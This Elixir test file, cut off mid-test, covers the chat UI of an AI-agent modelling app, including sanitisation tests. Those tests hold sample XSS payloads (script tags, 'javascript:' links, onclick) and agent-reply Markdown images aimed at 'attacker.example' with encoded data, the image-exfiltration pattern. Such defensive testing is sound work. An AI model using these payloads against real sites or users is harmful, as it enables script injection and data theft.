defmodule ClayWeb.ChatComponentsTest do
  use Clay.TestCase, async: true
  @moduletag area: :ui

  alias ClayWeb.ChatComponents
  alias ClayWeb.Chat.{Cards, Turn}
  import Phoenix.LiveViewTest, only: [render_component: 2]

  @tag spec: "clay.uploads.attachments_visible"
  test "the composer shows up to 8 attachments, then a chip with how many more" do
    composer = fn files ->
      render_component(&ClayWeb.Chat.Composer.composer/1,
        project: %{id: "p1"},
        form: Phoenix.Component.to_form(%{"text" => ""}),
        compare_files: Enum.map(1..files, &".clay/media/#{&1}.stl"),
        placeholder: "Message"
      )
      |> LazyHTML.from_fragment()
    end

    eight = composer.(8)
    assert Enum.count(LazyHTML.query(eight, "#composer-attachments .k-chip-wrap")) == 8
    assert Enum.empty?(LazyHTML.query(eight, "#composer-attachments[data-capped]"))
    assert Enum.empty?(LazyHTML.query(eight, "#composer-more"))

    nine = composer.(9)

    assert Enum.count(LazyHTML.query(nine, "#composer-attachments[data-capped] .k-chip-wrap")) ==
             9

    assert nine |> LazyHTML.query("#composer-more .kc-more-shut") |> LazyHTML.text() == "+2 more"
  end

  @tag spec: ["clay.drafting_rule.send_survives_reconnect", "clay.agent_runtime.mid_turn_input"]
  test "the queued composer hint does not name a backend" do
    composer = fn steers ->
      render_component(&ClayWeb.Chat.Composer.composer/1,
        project: %{id: nil, agent_backend: "codex"},
        form: Phoenix.Component.to_form(%{"text" => ""}),
        running: true,
        steers: steers,
        placeholder: "Message"
      )
      |> LazyHTML.from_fragment()
    end

    steering = composer.(true)

    hint = fn document ->
      document
      |> LazyHTML.query("#composer-form .kc-queued:not([data-delivery-note])")
      |> LazyHTML.text()
      |> String.trim()
    end

    assert hint.(steering) =~
             ~r/\AThe agent reads this at its next step\.\s+Queue instead\s+Interrupt & send\z/

    assert Enum.count(
             LazyHTML.query(steering, "#composer-send[aria-label='Send to the running turn']")
           ) == 1

    assert Enum.count(
             LazyHTML.query(
               steering,
               "#composer-form #composer-queue-send[type=submit][name=then][value=queue]"
             )
           ) == 1

    assert Enum.count(
             LazyHTML.query(
               steering,
               "#composer-form #composer-stop-send[type=submit][name=then][value=stop]"
             )
           ) == 1

    # A runtime that can't take it mid-turn queues it and offers Interrupt & send in one press.
    document = composer.(false)
    assert hint.(document) =~ ~r/\ASends when this turn ends\.\s+Interrupt & send\z/

    assert Enum.count(
             LazyHTML.query(
               document,
               "#composer-form #composer-stop-send[type=submit][name=then][value=stop]"
             )
           ) == 1

    assert Enum.count(
             LazyHTML.query(
               document,
               "#composer-delivery[phx-update='ignore'][data-delivery-note][hidden][role='status']"
             )
           ) == 1
  end

  @tag spec: "clay.agent_runtime.mid_turn_input"
  test "user message receipts reflect real delivery states and never claim sent prematurely" do
    note = fn fields ->
      render_component(&ChatComponents.entry/1,
        entry:
          Map.merge(
            %{"kind" => "user", "id" => "u1", "text" => "Make it flat", "queued" => true},
            fields
          ),
        project: %{static: true}
      )
      |> LazyHTML.from_fragment()
      |> LazyHTML.query(".kc-user-note")
      |> LazyHTML.text()
      |> String.trim()
    end

    assert note.(%{}) == "Queued for the next turn"
    assert note.(%{"delivery_state" => "queued"}) == "Queued for the next turn"
    assert note.(%{"delivery_state" => "sending"}) == "Sending to the running turn…"
    assert note.(%{"delivery_state" => "accepted"}) == "Sent to the running turn"
    assert note.(%{"delivery_state" => "declined"}) == "Not taken by the running turn · queued"
    assert note.(%{"delivery_state" => "cancelled"}) == "Cancelled"
    assert note.(%{"delivery_state" => "started_next_turn"}) == "Started next turn"
    # Legacy entries without delivery_state remain compatible.
    assert note.(%{"steered" => true}) == "Sent to the running turn"
    assert note.(%{"steered" => true, "received" => true}) == "Started next turn"
  end

  @tag spec: "clay.agent_runtime.mid_turn_input"
  test "message_state events fold edits, acceptance, decline and cancellation in arrange/2" do
    log = [
      e("user", "u1", %{
        "text" => "Original",
        "queued" => true,
        "delivery_state" => "queued",
        "at" => "2026-12-18T10:00:00Z"
      }),
      e("message_state", "ms1", %{"message" => "u1", "state" => "queued", "text" => "Edited"}),
      e("message_state", "ms2", %{"message" => "u1", "state" => "sending"}),
      e("message_state", "ms3", %{"message" => "u1", "state" => "declined"}),
      e("user", "u2", %{
        "text" => "Withdraw me",
        "queued" => true,
        "delivery_state" => "queued",
        "at" => "2026-12-18T10:00:01Z"
      }),
      e("message_state", "ms4", %{"message" => "u2", "state" => "cancelled"})
    ]

    {entries, nil} = ChatComponents.arrange(log)
    assert Enum.map(entries, & &1["id"]) == ["u1", "u2"]
    [u1, u2] = entries
    assert u1["text"] == "Edited"
    assert u1["delivery_state"] == "declined"
    refute u1["steered"]
    assert u2["delivery_state"] == "cancelled"
  end

  @tag spec: "clay.agent_runtime.mid_turn_input"
  test "pending_queue renders individual Edit, Steer now, Interrupt & send, and Cancel controls" do
    items = [
      %{id: "m1", text: "Tighten clearance", images: [], state: :queued, paused: false},
      %{id: "m2", text: "In flight", images: [], state: :sending, paused: false}
    ]

    doc =
      render_component(&ClayWeb.Chat.Composer.pending_queue/1,
        items: items,
        running: true,
        stopping: false,
        steers: true
      )
      |> LazyHTML.from_fragment()

    assert Enum.count(LazyHTML.query(doc, "#queued-edit-m1")) == 1
    assert Enum.count(LazyHTML.query(doc, "#queued-steer-m1")) == 1
    assert Enum.count(LazyHTML.query(doc, "#queued-send-now-m1")) == 1
    assert Enum.count(LazyHTML.query(doc, "#queued-cancel-m1")) == 1
    assert LazyHTML.text(LazyHTML.query(doc, "#queued-send-now-m1")) =~ "Interrupt & send"

    # In-flight steering item shows Sending… and hides edit/cancel controls.
    assert LazyHTML.text(LazyHTML.query(doc, "#queued-item-m2 .kc-queue-badge")) =~ "Sending…"
    assert Enum.empty?(LazyHTML.query(doc, "#queued-edit-m2"))
    assert Enum.empty?(LazyHTML.query(doc, "#queued-cancel-m2"))

    # Idle paused queue shows Send now instead of Interrupt & send and hides Steer now.
    idle_doc =
      render_component(&ClayWeb.Chat.Composer.pending_queue/1,
        items: [%{id: "m1", text: "Tighten clearance", images: [], state: :queued, paused: true}],
        running: false,
        stopping: false,
        steers: true
      )
      |> LazyHTML.from_fragment()

    assert LazyHTML.text(LazyHTML.query(idle_doc, "#pending-queue")) =~ "Paused after Stop"
    assert LazyHTML.text(LazyHTML.query(idle_doc, "#queued-send-now-m1")) =~ "Send now"
    assert Enum.empty?(LazyHTML.query(idle_doc, "#queued-steer-m1"))
  end

  test "worker XSS fixture renders inert while Markdown formatting survives" do
    html =
      render_component(&ChatComponents.entry/1,
        entry: %{"kind" => "assistant", "text" => File.read!("test/fixtures/runner/xss.md")},
        project: %{static: true}
      )

    document = LazyHTML.from_fragment(html)
    assert Enum.count(LazyHTML.query(document, "h1")) == 1
    assert Enum.count(LazyHTML.query(document, "strong")) == 1
    assert Enum.count(LazyHTML.query(document, "a[href='https://example.com']")) == 1
    assert Enum.empty?(LazyHTML.query(document, "script, svg, iframe, form, input, style"))

    assert Enum.empty?(
             LazyHTML.query(document, "[onerror], [onload], [onclick], [onfocus], [style]")
           )

    assert Enum.empty?(LazyHTML.query(document, "a[href^='javascript:'], img[src^='data:']"))
    assert Enum.count(LazyHTML.query(document, "pre code")) == 1
  end

  test "the final allowlist removes attributes and tags introduced by link rewriting" do
    {:safe, html} =
      ClayWeb.Markdown.render("hello", fn _ ->
        ~s|<p style="color:red" phx-click="delete">Hello</p><script>alert(1)</script><a href="javascript:alert(1)" onclick="alert(1)">Bad</a>|
      end)

    document = LazyHTML.from_fragment(html)
    assert Enum.count(LazyHTML.query(document, "p")) == 1

    assert Enum.empty?(
             LazyHTML.query(document, "script, [style], [phx-click], [onclick], a[href]")
           )
  end

  describe "agent images" do
    @tag :tmp_dir
    test "a remote image is a link, so rendering the reply contacts no host", %{tmp_dir: dir} do
      text = "Done. ![ok](https://attacker.example/p?d=QUJD) ![](https://attacker.example/q)"

      for project <- [%{static: true}, %Clay.Project{dir: dir, slug: "zt"}] do
        document =
          render_component(&ChatComponents.entry/1,
            entry: %{"kind" => "assistant", "text" => text},
            project: project
          )
          |> LazyHTML.from_fragment()

        assert Enum.empty?(LazyHTML.query(document, "img"))

        assert document
               |> LazyHTML.query("a[href='https://attacker.example/p?d=QUJD']")
               |> LazyHTML.text() == "ok"

        assert document
               |> LazyHTML.query("a[href='https://attacker.example/q']")
               |> LazyHTML.text() == "https://attacker.example/q"
      end
    end

    @tag :tmp_dir
    test "a project image opens through the project's file route", %{tmp_dir: dir} do
      File.write!(Path.join(dir, "render.png"), "png")
      project = %Clay.Project{dir: dir, slug: "zt"}

      document =
        render_component(&ChatComponents.entry/1,
          entry: %{"kind" => "assistant", "text" => "![front](render.png)"},
          project: project
        )
        |> LazyHTML.from_fragment()

      assert Enum.empty?(LazyHTML.query(document, "img"))
      href = Clay.Downloads.file_url(project, "render.png")
      assert document |> LazyHTML.query("a[href='#{href}']") |> LazyHTML.text() == "front"
    end

    test "link rewriting cannot add an image" do
      {:safe, html} =
        ClayWeb.Markdown.render("hello", fn _ -> ~s(<img src="https://attacker.example/p">) end)

      assert Enum.empty?(LazyHTML.query(LazyHTML.from_fragment(html), "img"))
    end
  end

  defp e(kind, id, fields \\ %{}), do: Map.merge(%{"kind" => kind, "id" => id}, fields)

  describe "drafting comments" do
    @describetag spec: "clay.drafting_comments.visible_state"

    test "comments follow their own activity across tools and two turns" do
      user = e("user", "1", %{"at" => "2026-10-04T10:00:00Z"})
      tool = e("tool", "2", %{"name" => "look", "at" => "2026-10-04T10:00:01Z"})
      first = comment("3")
      more = e("tool", "4", %{"name" => "scene", "at" => "2026-10-04T10:00:04Z"})
      second = comment("5")
      reply = e("assistant", "6", %{"at" => "2026-10-04T10:00:06Z"})
      next = e("tool", "7", %{"name" => "look", "at" => "2026-10-04T10:00:07Z"})
      last = comment("8")

      {entries, nil} =
        ChatComponents.arrange([user, tool, first, more, second, reply, next, last],
          running: true
        )

      assert Enum.map(entries, & &1["id"]) == ~w(1 activity-2 3 5 6 activity-7 8)
      [_, done, _, _, _, working, _] = entries
      assert done["tools"] == [tool, more]
      assert done["since"] == user["at"]
      assert done["ended"] == reply["at"]
      assert working["since"] == reply["at"]
      assert working["state"] == "working"
      assert ChatComponents.open_turn(entries) == working

      live = %{"phase" => "waiting", "since" => 123}
      updated = ChatComponents.with_live(entries, live)
      assert Enum.map(updated, & &1["id"]) == Enum.map(entries, & &1["id"])
      assert Enum.at(updated, 1) == done
      assert ChatComponents.open_turn(updated)["live"] == live
      assert List.last(updated) == last
      assert ChatComponents.with_live(entries, nil) == entries
      assert ChatComponents.chat_state(updated, [], true).turn["id"] == working["id"]
    end

    test "a comment before a tool advances neither the turn start nor thinking time" do
      user = e("user", "1", %{"at" => "2026-10-04T10:00:00Z"})
      pending = comment("2")
      tool = e("tool", "3", %{"name" => "look", "at" => "2026-10-04T10:00:03Z"})
      {thinking, nil} = ChatComponents.arrange([user, pending], running: true)
      assert ChatComponents.chat_state(thinking, [], true).thinking_since == user["at"]
      assert ChatComponents.with_live(thinking, %{"phase" => "waiting"}) == thinking
      {entries, nil} = ChatComponents.arrange([user, pending, tool], running: true)
      assert Enum.map(entries, & &1["id"]) == ~w(1 2 activity-3)
      assert ChatComponents.open_turn(entries)["since"] == user["at"]
    end

    test "idle waiting becomes next and carried rows stay hidden" do
      log = [comment("waiting"), Map.put(comment("carried"), "state", "carried")]
      {entries, nil} = ChatComponents.arrange(log)
      assert Enum.map(entries, & &1["state"]) == ~w(next carried)
      assert ChatComponents.hidden?(List.last(entries))
      refute ChatComponents.hidden?(hd(entries))
      {running, nil} = ChatComponents.arrange(log, running: true)
      assert hd(running)["state"] == "waiting"
      refute ChatComponents.open_turn(running)
    end

    test "each visible row pins its status text, escapes text, and carried draws nothing" do
      for {state, text, glyph} <- [
            {"waiting", "The agent reads this at its next step", ".k-ring"},
            {"received", "The agent has it", ".hero-check-mini"},
            {"next", "Goes with your next message", ".hero-clock-mini"},
            {"dropped", "Not sent: you started a new conversation", ".hero-x-mark-mini"}
          ] do
        entry =
          Map.merge(comment(state), %{
            "state" => state,
            "text" => "<script>bad()</script>",
            "label" => "Wall: 1.6 mm"
          })

        doc =
          render_component(&ChatComponents.entry/1, entry: entry, project: %{static: true})
          |> LazyHTML.from_fragment()

        assert doc
               |> LazyHTML.query("#pad-comment-#{state} [role=status]")
               |> LazyHTML.text()
               |> String.trim() == text

        assert Enum.any?(LazyHTML.query(doc, "#pad-comment-#{state} #{glyph}"))
        assert Enum.empty?(LazyHTML.query(doc, "script"))
        assert doc |> LazyHTML.query(".kc-bubble") |> LazyHTML.text() == entry["text"]

        assert doc |> LazyHTML.query("p.kc-user-note") |> LazyHTML.text() =~
                 "About the note: Wall: 1.6 mm"
      end

      doc =
        render_component(&ChatComponents.entry/1,
          entry: Map.put(comment("carried"), "state", "carried"),
          project: %{static: true}
        )
        |> LazyHTML.from_fragment()

      assert Enum.empty?(LazyHTML.query(doc, ".kc-user"))
    end
  end

  defp comment(id) do
    e("pad_comment", id, %{
      "text" => "Make the walls 2 mm instead",
      "state" => "waiting",
      "at" => "2026-10-04T10:00:02Z"
    })
  end

  describe "arrange/1" do
    test "a question moves after its turn's closing text and is answered by the next user message" do
      log = [
        e("user", "1", %{"text" => "make a hook"}),
        e("tool", "2"),
        e("question", "3", %{"text" => "Which lock?", "options" => ["Tongue", "Screws"]}),
        e("assistant", "4", %{"text" => "Two ways to lock it."}),
        e("user", "5", %{"text" => "Tongue"}),
        e("assistant", "6")
      ]

      {entries, open} = ChatComponents.arrange(log)

      assert Enum.map(entries, & &1["id"]) == ~w(1 activity-2 4 3 5 6)
      assert %{"answered" => true, "answer" => "Tongue"} = Enum.find(entries, &(&1["id"] == "3"))
      assert open == nil
    end

    test "the last unanswered question is open and left out of the log; one it replaced stays, unanswered" do
      log = [
        e("user", "1", %{"text" => "hi"}),
        e("question", "2", %{"text" => "First?"}),
        e("question", "3", %{"text" => "Second?"}),
        e("assistant", "4")
      ]

      {entries, open} = ChatComponents.arrange(log)

      assert Enum.map(entries, & &1["id"]) == ~w(1 4 2)
      refute Enum.find(entries, &(&1["id"] == "2"))["answered"]
      assert open["id"] == "3"
    end

    test "every question of a turn is answered by the one reply, in the order asked" do
      log = [
        e("question", "1"),
        e("question", "2"),
        e("assistant", "3"),
        e("user", "4", %{"text" => "ok"})
      ]

      {entries, nil} = ChatComponents.arrange(log)

      assert Enum.map(entries, & &1["id"]) == ~w(3 1 2 4)
      assert Enum.all?(Enum.take(entries, -3) |> Enum.take(2), &(&1["answer"] == "ok"))
    end

    test "a reply that is one of the options is marked picked; the answered row stands in for it" do
      log = [
        e("question", "1", %{
          "text" => "Which?",
          "options" => [%{"label" => "One plaque"}, "Loose"]
        }),
        e("user", "2", %{"text" => "One plaque"}),
        e("question", "3", %{"text" => "Colour?", "options" => ["Red"]}),
        e("user", "4", %{"text" => "Blue, please"})
      ]

      {entries, nil} = ChatComponents.arrange(log)

      assert %{"picked" => true} = Enum.find(entries, &(&1["id"] == "2"))
      refute Enum.find(entries, &(&1["id"] == "4"))["picked"]
      assert ChatComponents.hidden?(Enum.find(entries, &(&1["id"] == "2")))
    end
  end

  @tag spec: ["clay.studio_feedback.queued_turn", "clay.studio_reel.turn_summary"]
  test "persisted turn boundaries retain one card through replies, queue, Stop and late pictures" do
    at = &"2026-11-07T10:00:#{String.pad_leading(to_string(&1), 2, "0")}Z"
    start = e("turn_start", "stable", %{"at" => at.(0)})
    queued = e("user", "queued", %{"queued" => true, "text" => "Then a lid", "at" => at.(2)})

    usage =
      e("status", "meter", %{
        "usage" => %{"backend" => "codex", "payer" => "unknown", "output" => 12},
        "at" => at.(4)
      })

    log = [
      start,
      e("tool", "read", %{"name" => "Read", "at" => at.(1)}),
      queued,
      e("assistant", "reply", %{"text" => "Checking the lid", "at" => at.(3)}),
      usage,
      e("tool", "edit", %{"name" => "Edit", "at" => at.(5)})
    ]

    {live, nil} = ChatComponents.arrange(log, running: true)
    assert [turn | _] = live
    assert turn["id"] == "activity-stable"
    assert ChatComponents.open_turn(live) == turn
    assert turn["usage_entry"] == usage
    assert Enum.map(turn["tools"], & &1["id"]) == ["read", "edit"]
    assert Enum.count(live, &(&1["kind"] == "activity")) == 1

    stopped =
      log ++
        [
          e("status", "stop", %{"text" => "Stopped.", "at" => at.(8)}),
          e("turn_end", "end", %{"turn_id" => "stable", "at" => at.(9)}),
          e("pad_item", "late", %{"source" => "look", "pictures" => ["gone.png"], "at" => at.(20)})
        ]

    {reloaded, nil} = ChatComponents.arrange(stopped)
    assert [closed | _] = reloaded
    assert closed["id"] == turn["id"]
    assert closed["ended"] == at.(8)
    assert closed["pad"]["pictures"] == 1
    assert closed["usage_entry"] == usage
    assert Enum.count(reloaded, &(&1["kind"] == "activity")) == 1
    assert Enum.find_index(reloaded, &(&1["id"] == queued["id"])) > 0
    doc = render_component(&Turn.line/1, turn: closed) |> LazyHTML.from_fragment()
    assert Enum.count(LazyHTML.query(doc, ".kc-turn-chapter")) == 2
    assert Enum.count(LazyHTML.query(doc, ".kc-rawlog-name")) == 2
    assert Enum.count(LazyHTML.query(doc, "#usage-meter")) == 1
  end

  @tag spec: "clay.agent_runtime.usage_line"
  test "card usage retains plan, billed, unknown and unpriced disclosures" do
    usage = %{
      "backend" => "claude",
      "ordinary_input" => 1200,
      "cache_write" => 20,
      "cache_read" => 80,
      "output" => 40,
      "estimated_cost_usd" => 0.114567,
      "pricing_basis" => "Recorded provider pricing",
      "at" => "2026-11-07T10:00:00Z"
    }

    for payer <- ["plan", "api_key", "clay", "extra_usage", nil] do
      plan =
        if payer == "plan",
          do: %{"label" => "Claude plan", "window" => "seven_day", "used_percent" => 4},
          else: nil

      row = usage |> Map.put("payer", payer) |> Map.put("plan", plan)

      turn =
        Turn.start(e("turn_start", "usage-turn", %{}))
        |> Turn.add(e("status", "usage-row", %{"usage" => row}))

      doc = render_component(&Turn.line/1, turn: turn) |> LazyHTML.from_fragment()
      text = doc |> LazyHTML.query(".kc-usage") |> LazyHTML.text()
      assert text =~ "1200 input"
      summary = doc |> LazyHTML.query(".kc-usage > .kc-status") |> LazyHTML.text()
      refute summary =~ "input"
      refute summary =~ "cache"
      assert summary =~ "0.11"

      if payer in ["api_key", "clay", "extra_usage"] do
        assert text =~ "0.114567"
        assert Enum.count(LazyHTML.query(doc, ".kc-usage-estimate:not([open])")) == 1
        refute text =~ "API equivalent"
      else
        assert text =~ "API equivalent $0.11"
        assert text =~ "Recorded provider pricing"
        assert text =~ "0.114567"

        if payer == "plan" do
          assert text =~ "7-day window 4% used"
          assert text =~ "not billed"
        else
          refute text =~ "not billed"
          refute text =~ "Claude plan"
        end
      end
    end

    unpriced = Map.drop(usage, ~w(estimated_cost_usd pricing_basis))

    doc =
      render_component(&ChatComponents.usage_meter/1,
        entry: e("status", "unknown", %{"usage" => unpriced})
      )
      |> LazyHTML.from_fragment()

    refute LazyHTML.text(doc) =~ "API equivalent $"
    assert LazyHTML.text(doc) =~ "1200 input"
    summary = doc |> LazyHTML.query(".kc-usage > .kc-status") |> LazyHTML.text()
    assert summary == "Payer unknown · API equivalent unknown"

    for plan <- [
          nil,
          %{"label" => "Claude plan"},
          %{"label" => 42, "window" => 9, "used_percent" => 3}
        ] do
      row = usage |> Map.put("payer", "plan") |> Map.put("plan", plan)

      doc =
        render_component(&ChatComponents.usage_meter/1,
          entry: e("status", "unknown-plan", %{"usage" => row})
        )
        |> LazyHTML.from_fragment()

      summary = doc |> LazyHTML.query(".kc-usage > .kc-status") |> LazyHTML.text()
      assert summary =~ "window unknown"
      refute summary =~ "0%"
      assert Enum.count(LazyHTML.query(doc, ".kc-usage-estimate:not([open])")) == 1
    end
  end

  @tag spec: ["clay.agent_runtime.usage_line", "clay.studio_feedback.queued_turn"]
  test "a retry keeps each usage disclosure and ignores another turn's terminal marker" do
    start = e("turn_start", "retry", %{"at" => "2026-11-07T10:00:00Z"})

    first =
      e("status", "partial", %{"usage" => %{"payer" => "plan", "estimated_cost_usd" => 0.01}})

    final = e("status", "final", %{"usage" => %{"estimated_cost_usd" => nil}})

    {entries, nil} =
      ChatComponents.arrange(
        [start, first, e("turn_end", "foreign", %{"turn_id" => "other"}), final],
        running: true
      )

    assert [turn] = entries
    assert turn["state"] == "working"
    assert turn["usage_entries"] == [first, final]
    doc = render_component(&Turn.line/1, turn: turn) |> LazyHTML.from_fragment()
    assert Enum.count(LazyHTML.query(doc, ".kc-usage")) == 2
    assert LazyHTML.text(LazyHTML.query(doc, "#usage-partial")) =~ "not billed"
    refute LazyHTML.text(LazyHTML.query(doc, "#usage-final")) =~ "not billed"
  end

  @tag spec: "clay.studio_reel.turn_summary"
  test "summary chips stay bounded and the nested log retains every distinct call" do
    turn =
      Enum.reduce(1..20, Turn.start(e("turn_start", "bounded", %{})), fn n, turn ->
        Turn.add(turn, e("tool", "step-#{n}", %{"name" => "render", "summary" => "part_#{n}"}))
      end)

    doc = render_component(&Turn.line/1, turn: turn) |> LazyHTML.from_fragment()
    assert Enum.count(LazyHTML.query(doc, ".kc-turn-chapter")) == 8
    assert Enum.count(LazyHTML.query(doc, ".kc-rawlog-name")) == 20
  end

  describe "turns" do
    for order <- [:stop_first, :usage_first] do
      @tag spec: "clay.agent_runtime.stop"
      test "late stopped work stays in one card with #{order} and the next request stays separate" do
        at = &"2026-11-06T02:47:#{String.pad_leading(to_string(&1), 2, "0")}Z"
        user = e("user", "request", %{"text" => "Make a lid", "at" => at.(0)})
        tool = e("tool", "edit", %{"name" => "Edit", "at" => at.(1)})

        picture = fn id, second ->
          e("pad_item", id, %{
            "source" => "look",
            "pictures" => ["#{id}.png"],
            "at" => at.(second),
            "area_id" => "lid",
            "area_name" => "Press-fit lid"
          })
        end

        first = picture.("first", 10)
        stop = e("status", "stop", %{"text" => "Stopped.", "at" => at.(34)})
        usage = e("status", "usage", %{"usage" => %{"output" => 3}, "at" => at.(33)})

        ending =
          if unquote(order) == :stop_first,
            do: [stop, %{usage | "at" => at.(35)}],
            else: [usage, stop]

        notice =
          e("status", "uncopied", %{
            "text" => "Not in your design yet: Press-fit lid",
            "at" => at.(36)
          })

        late = picture.("late", 37)
        log = [user, tool, first] ++ ending ++ [notice, late]

        {entries, nil} = ChatComponents.arrange(log)
        assert [turn] = Enum.filter(entries, &(&1["kind"] == "activity"))
        assert turn["id"] == "activity-edit"
        assert turn["state"] == "done"
        assert turn["ended"] == at.(if(unquote(order) == :stop_first, do: 34, else: 33))
        assert Turn.label(turn) =~ "edited the model"
        assert turn["pad"]["pictures"] == 2
        assert turn["pad"]["area_count"] == 1
        assert turn["pad"]["recent"] == [first, late]

        assert Enum.map(Enum.reject(entries, &(&1["kind"] == "activity")), & &1["id"]) ==
                 ["request"] ++ Enum.map(ending, & &1["id"]) ++ ["uncopied"]

        next = e("user", "next", %{"text" => "Check the box", "at" => at.(40)})
        {continued, nil} = ChatComponents.arrange(log ++ [next, picture.("next-picture", 41)])
        assert [previous, current] = Enum.filter(continued, &(&1["kind"] == "activity"))
        assert previous == turn
        assert current["id"] == "activity-next-picture"
        assert current["pad"]["pictures"] == 1

        # Fresh CLI work may start without another user event after Stop.
        fresh_work = e("tool", "fresh-work", %{"name" => "Read", "at" => at.(40)})
        {queued, nil} = ChatComponents.arrange(log ++ [fresh_work, picture.("fresh-picture", 41)])
        assert [previous, current] = Enum.filter(queued, &(&1["kind"] == "activity"))
        assert previous == turn
        assert current["id"] == "activity-fresh-work"
        assert current["pad"]["pictures"] == 1
      end
    end

    test "each run of tool calls is one turn, from the entry before it to the one after it" do
      log = [
        e("user", "1", %{"text" => "taller", "at" => "2026-10-04T10:00:00Z"}),
        e("tool", "2", %{"name" => "Read", "summary" => "x.scad", "at" => "2026-10-04T10:00:05Z"}),
        e("tool", "3", %{"name" => "Edit", "summary" => "x.scad", "at" => "2026-10-04T10:00:09Z"}),
        e("assistant", "4", %{"text" => "Now rendering.", "at" => "2026-10-04T10:00:20Z"}),
        e("tool", "5", %{"name" => "render", "summary" => "stand", "at" => "2026-10-04T10:00:21Z"})
      ]

      {entries, nil} = ChatComponents.arrange(log, running: true)

      assert [user, done, reply, running] = entries
      assert user["id"] == "1" and reply["id"] == "4"

      assert %{"id" => "activity-2", "state" => "done", "since" => "2026-10-04T10:00:00Z"} = done
      assert done["ended"] == "2026-10-04T10:00:20Z"
      assert length(done["tools"]) == 2
      assert Turn.label(done) == "Worked for 20 s · edited the model and looked through the files"

      assert %{"id" => "activity-5", "state" => "working", "ended" => nil} = running
      assert ChatComponents.open_turn(entries) == running
      assert Turn.label(running, %{"stand" => "Stand"}) == "Rendering the stand"
    end

    test "an add_object that carves or adds reads as carving or adding to its part, from the call's summary" do
      input = %{
        "id" => "stand_hole",
        "role" => "volume",
        "parent" => "stand",
        "volume" => %{"kind" => "carve"}
      }

      summary = Clay.Agent.Backend.tool_summary(input)
      assert summary == "stand_hole · carve stand"

      # Some models send the nested map, or the whole call, as JSON.
      sent = Jason.encode!(%{input | "volume" => Jason.encode!(input["volume"])})
      assert Clay.Agent.Backend.tool_summary(sent) == summary
      assert Clay.Agent.Backend.tool_summary(%{input | "volume" => "{nope"}) == "stand_hole"

      names = %{"stand" => "Stand", "stand_hole" => "Hole"}
      phrase = &Turn.phrase(%{"name" => "add_object", "summary" => &1}, names)
      assert phrase.(summary) == {"Carving the stand", "Carved the stand", :add}
      assert phrase.("stand_hole") == {"Adding the hole", "Added the hole", :add}

      add = %{input | "id" => "stand_block", "volume" => %{"kind" => "add"}}
      assert Clay.Agent.Backend.tool_summary(add) == "stand_block · add stand"

      assert phrase.(Clay.Agent.Backend.tool_summary(add)) ==
               {"Adding to the stand", "Added to the stand", :add}
    end

    test "steps merge repeated phrases and keep tool names out of level 1 and 2" do
      at = &"2026-10-04T10:00:#{String.pad_leading(to_string(&1), 2, "0")}Z"

      turn =
        [
          e("tool", "1", %{"name" => "Edit", "summary" => "a.scad", "at" => at.(0)}),
          e("tool", "2", %{"name" => "Edit", "summary" => "a.scad", "at" => at.(4)}),
          e("tool", "3", %{"name" => "check_fit", "summary" => "", "at" => at.(6)}),
          e("tool", "4", %{"name" => "ask_user", "summary" => "Which?", "at" => at.(9)}),
          e("tool", "5", %{"name" => "variants", "summary" => "knob · A / B / C", "at" => at.(9)})
        ]
        |> Turn.group()
        |> hd()

      steps = Turn.steps(turn)

      assert Enum.map(steps, & &1.done) == [
               "Edited the model",
               "Checked how the parts fit",
               "Drew 3 options"
             ]

      assert Enum.map(steps, & &1.secs) == [6, 3, 0]

      for step <- steps,
          text <- [step.now, step.done],
          name <- ~w(check_fit variants ask_user),
          do: refute(text =~ name)
    end

    test "narration joins its turn: the line reads the newest line, the steps list them" do
      log = [
        e("user", "1", %{"text" => "a flexi bat", "at" => "2026-10-04T10:00:00Z"}),
        e("narration", "2", %{
          "text" => "Planning a bat that flaps",
          "at" => "2026-10-04T10:00:04Z"
        }),
        e("tool", "3", %{
          "name" => "Write",
          "summary" => "bat.scad",
          "at" => "2026-10-04T10:01:00Z"
        }),
        e("narration", "4", %{
          "text" => "Shaping wings that swing on printed pins",
          "at" => "2026-10-04T10:01:10Z"
        }),
        e("tool", "5", %{"name" => "render", "summary" => "bat", "at" => "2026-10-04T10:01:30Z"})
      ]

      {[_user, running], nil} = ChatComponents.arrange(log, running: true)

      assert %{"id" => "activity-2", "state" => "working"} = running
      assert length(running["tools"]) == 2 and length(running["lines"]) == 2
      assert Turn.label(running) == "Shaping wings that swing on printed pins"

      assert [%{state: "done", secs: 66}, %{state: "now"}] = Turn.steps(running)

      done = Turn.close(running, "2026-10-04T10:02:00Z")
      assert Turn.label(done) == "Worked for 2 min · edited the model and rendered the bat"

      assert Enum.map(Turn.steps(done), & &1.done) == [
               "Planning a bat that flaps",
               "Shaping wings that swing on printed pins"
             ]
    end

    test "the live detail says what the agent is doing this moment, in words" do
      at = 1_792_000_000_000
      assert Turn.detail(%{"phase" => "thinking", "since" => at}) == {"Thinking it through", at}
      assert Turn.detail(%{"phase" => "waiting", "since" => at}) == {"Waiting on the model", at}

      assert Turn.detail(%{"phase" => "writing", "tool" => "Write", "lines" => 120}) ==
               {"Writing the model · 120 lines", nil}

      assert Turn.detail(
               %{"phase" => "running", "tool" => "render", "target" => "bat", "since" => at},
               %{"bat" => "Flexi bat"}
             ) == {"Rendering the flexi bat", at}

      assert Turn.detail(%{"phase" => "retrying", "attempt" => 2, "max" => 10}) ==
               {"The model is busy, trying again (2 of 10)", nil}

      assert Turn.detail(%{"phase" => "running", "tool" => "mystery", "since" => at}) == nil
      assert Turn.detail(nil) == nil
    end

    @tag spec: "clay.drafting_rule.thinking_progress"
    test "thinking reports live tokens, then replaces stale narration after ninety seconds" do
      [turn] = Turn.group([e("narration", "1", %{"text" => "Sketching a bat"})], running: true)

      for {age, label, hint} <- [
            {89_000, "Sketching a bat", false},
            {91_000, "Working out the design", true}
          ] do
        live = %{
          "phase" => "thinking",
          "since" => System.system_time(:millisecond) - age,
          "tokens" => 32_400
        }

        document =
          render_component(&Turn.line/1, turn: Map.put(turn, "live", live))
          |> LazyHTML.from_fragment()

        assert LazyHTML.text(LazyHTML.query(document, ".k-activity-what")) == label
        assert LazyHTML.text(LazyHTML.query(document, ".k-activity-detail")) =~ "32k tokens"

        assert Enum.empty?(LazyHTML.query(document, "#turn-#{turn["id"]}-thinking-help")) ==
                 not hint

        if hint, do: assert(LazyHTML.text(document) =~ "Stop starts the thinking over.")
      end
    end

    test "a running turn draws its live detail under the line, and drops a repeat of it" do
      [turn] =
        Turn.group(
          [e("narration", "1", %{"text" => "Sketching a bat", "at" => "2026-10-04T10:00:00Z"})],
          running: true
        )

      live = %{"phase" => "thinking", "since" => System.system_time(:millisecond)}
